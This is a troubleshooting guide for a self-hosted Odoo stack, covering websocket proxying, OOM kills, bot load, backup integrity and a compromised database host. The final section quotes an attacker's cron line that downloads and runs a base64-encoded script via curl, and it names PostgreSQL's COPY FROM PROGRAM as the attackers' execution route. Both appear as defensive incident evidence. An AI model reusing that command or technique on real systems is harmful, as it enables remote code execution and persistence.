# Troubleshooting (from real incidents)

Each case comes from running this kind of setup in production.

## Realtime screens stop refreshing (POS, kitchen display, chat)

**Symptom:** pages load fine, but POS orders don't appear on the kitchen
display until someone reloads. Browser console shows the websocket failing.

**Causes found:**
1. nginx was not forwarding the upgrade handshake. `/websocket` needs
   `proxy_http_version 1.1`, `Upgrade` and `Connection: upgrade` headers.
2. After merging two Odoo services into one, `gevent_port` was missing from
   the remaining config, so nothing listened on 8072.
3. A process from the old, *disabled* service was still alive and holding
   port 8072. `systemctl disable` does not stop running processes.

**Checks:**
```bash
docker compose exec odoo python3 -c "import socket; socket.create_connection(('localhost', 8072), timeout=3)"
ss -ltnp | grep 8072          # on a non-Docker host: who owns the port?
```
Also confirm the `bus` module is installed in that tenant's database.

## 502 Bad Gateway after some days of uptime

**Symptom:** nginx alive, Odoo gone, `systemctl status` shows exit code 137.

**Cause:** a worker leaked memory for days, the host ran out of RAM and the
kernel OOM killer stopped Odoo.

**Fix:** set `limit_memory_soft` / `limit_memory_hard` so Odoo recycles its own
workers long before the host is in trouble, and alert on memory with
`monitor.sh` instead of discovering it from users.

## PostgreSQL at 100%, RAM at 90%+, everything slow

**Symptom:** hundreds of queries per second, lots of waiting locks, all of them
`INSERT`/`UPDATE` on `website_visitor`.

**Cause:** a bot hammering the public website (thousands of requests, many
with `PROPFIND`). Each anonymous hit creates or updates a visitor record.

**Fix:**
- Reject non-standard methods and unknown hosts at nginx (done in this stack).
- Block the offending IPs / put the site behind Cloudflare.
- Clean the table once the attack stops:
  `TRUNCATE website_visitor CASCADE;` (only tracking data).

## Restored database shows broken images

**Cause:** only the SQL dump was restored; the filestore was not backed up.

**Fix:** always back up both (`backup.sh` does), and test a restore regularly.
The CI pipeline of this repo restores a backup on every push for that reason.

## Backups said "ok" but the filestore archive was empty

**Symptom:** the nightly log shows every tenant as `ok`, but restoring one
gives broken images and the `.filestore.tar.gz` is a few bytes.

**Cause:** the Odoo container was down while the backup ran. In bash,
`set -e` is silently ignored inside a function called from `cmd || ...`, so
the failed `docker compose exec` did not stop the tenant's backup.

**Fix:** `backup.sh` runs each tenant in a subshell outside any condition,
writes `.partial` files and verifies them before renaming. The CI pipeline
stops Odoo and checks that the backup now fails with exit code 1.

## Suspicious cron jobs in the `postgres` user

**Symptom:** `crontab -l -u postgres` shows something like
`curl -s http://<ip>/... | base64 -d | bash`.

**Cause:** PostgreSQL was reachable from the internet with weak credentials;
attackers use `COPY ... FROM PROGRAM` to run commands as `postgres`.

**Fix:** remove the cron, rotate passwords, never publish 5432, check for other
persistence (authorized_keys, systemd units). In this stack PostgreSQL has no
published port and gets a random 32-char password from `make init`.
